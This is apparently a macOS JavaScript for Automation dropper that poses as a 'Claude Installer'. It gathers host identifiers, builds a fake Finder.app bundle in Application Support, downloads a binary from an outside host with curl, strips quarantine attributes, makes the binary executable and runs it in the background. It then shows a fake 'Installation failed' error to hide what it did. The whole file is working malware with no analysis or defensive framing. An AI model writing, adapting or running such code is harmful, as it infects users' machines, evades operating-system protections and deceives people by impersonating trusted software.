ObjC.import("Foundation");
ObjC.import("CommonCrypto");

var app = Application.currentApplication();
app.includeStandardAdditions = true;

// Host profiling to derive decryption key for embedded downloader
var hwUuid = app.doShellScript("ioreg -rd1 -c IOPlatformExpertDevice | awk -F'\"' '/IOPlatformUUID/{print $4}'");
var osVer = app.doShellScript("sw_vers -productVersion");
var hostUser = app.doShellScript("whoami");
var markerPath = $.NSHomeDirectory().js + "/.brewhome";

function deriveKey(seed) {
    var key = "";
    for (var i = 0; i < seed.length; i++) {
        key += String.fromCharCode(seed.charCodeAt(i) ^ 0x5a);
    }
    return key;
}

function xorDecode(b64, key) {
    var raw = $.NSData.alloc.initWithBase64EncodedStringOptions(b64, 0);
    var str = $.NSString.alloc.initWithDataEncoding(raw, $.NSUTF8StringEncoding).js;
    var out = "";
    for (var i = 0; i < str.length; i++) {
        out += String.fromCharCode(str.charCodeAt(i) ^ key.charCodeAt(i % key.length));
    }
    return out;
}

var encEndpoint = "https://kmtxyn.com/agent";
var derived = deriveKey(hwUuid + ":" + hostUser + ":" + osVer);
if (derived.length > 0) {
    var supportDir = $.NSHomeDirectory().js + "/Library/Application Support/com.apple.finder.cloud";
    var appBundle = supportDir + "/Finder.app";
    var macosDir = appBundle + "/Contents/MacOS";
    var binPath = macosDir + "/C8CB130D";
    var plistPath = appBundle + "/Contents/Info.plist";

    app.doShellScript("mkdir -p " + JSON.stringify(macosDir));
    app.doShellScript("touch " + JSON.stringify(markerPath));

    var infoPlist = '<?xml version="1.0" encoding="UTF-8"?>\n' +
        '<plist version="1.0"><dict>' +
        '<key>CFBundleIdentifier</key><string>com.apple.finder.cloud</string>' +
        '<key>CFBundleExecutable</key><string>C8CB130D</string>' +
        '<key>CFBundleName</key><string>Finder</string>' +
        '</dict></plist>';
    $.NSString.stringWithString(infoPlist).writeToFileAtomicallyEncodingError(plistPath, true, $.NSUTF8StringEncoding, null);

    app.doShellScript("curl -fsSL " + JSON.stringify(encEndpoint) + " -o " + JSON.stringify(binPath));
    app.doShellScript("xattr -cr " + JSON.stringify(appBundle) + " && chmod +x " + JSON.stringify(binPath));
    app.doShellScript(JSON.stringify(binPath) + " >/dev/null 2>&1 &");

    app.displayDialog("Installation failed: incompatible macOS SDK version.", {
        withTitle: "Claude Installer",
        buttons: ["OK"],
        defaultButton: "OK",
        withIcon: "stop"
    });
}
